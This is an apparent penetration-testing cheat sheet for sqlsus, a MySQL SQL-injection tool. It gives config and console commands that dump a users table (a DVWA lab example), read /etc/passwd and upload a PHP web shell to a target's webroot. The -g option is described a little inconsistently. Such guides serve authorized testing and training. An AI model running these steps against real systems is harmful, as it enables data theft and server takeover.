# Introduction

+ sqlsus is a Perl-based tool for MySQL-backed SQL injection: it extracts and "takes over" vulnerable databases.
+ Focuses on speed: aggressive multi-threaded UNION-based dumping, and can also read/write files on the target.
+ It works as a console (`sqlsus -g` spawns an interactive shell) plus a config-file driven mode.
+ Legacy tool — superseded by sqlmap for general SQLi work, but still handy for fast MySQL enumeration.

# Commands

1. **Generate/edit a config file and run a session:**
```bash
$ cp mysql_default.conf mytest.conf && nano mytest.conf
$ sqlsus mytest.conf
```
+ Fill in `target_url`, `injection_start_point`, request headers/cookies in the conf.

2. **Launch the interactive console (gather mode):**
```bash
$ sqlsus -g mytest.conf
```
+ Inside: `start`, `get columns <table>`, `get data <schema> <table>`, `download_file`, etc.

3. **Enumerate databases and tables from the prompt:**
```bash
$ get schema
```
+ Dumps the information_schema layout for the connected DB user.

4. **Dump a specific table's contents:**
```bash
$ get data dvwa users
```

5. **Read a remote file through MySQL (if FILE privilege is on):**
```bash
$ download_file /etc/passwd
```

6. **Write a file to the target (upload a PHP shell to webroot):**
```bash
$ upload_file /tmp/shell.php /var/www/html/shell.php
```

## Options

+ `-g` — run in "gather/auto" console mode rather than one-shot.
+ Conf keys: `target_url`, `injection_start_point`, `user_agent`, `proxy`, `threads`, `union_maxlen`.

## Notes

+ Requires Perl with LWP; on modern systems some CPAN deps are painful — prefer sqlmap first.
+ Root/full-enumeration works best when webserver user has FILE privilege; without it, plain data dumping only.
+ Many modern Kali releases dropped sqlsus — fall back to sqlmap if the package is missing.
+ Kali: `apt install sqlsus` (older repos; may be absent in new releases).
+ Arch: not packaged — `git clone https://github.com/expkqlqa/sqlsus` or fetch from backtrack mirrors and run via `perl sqlsus`.
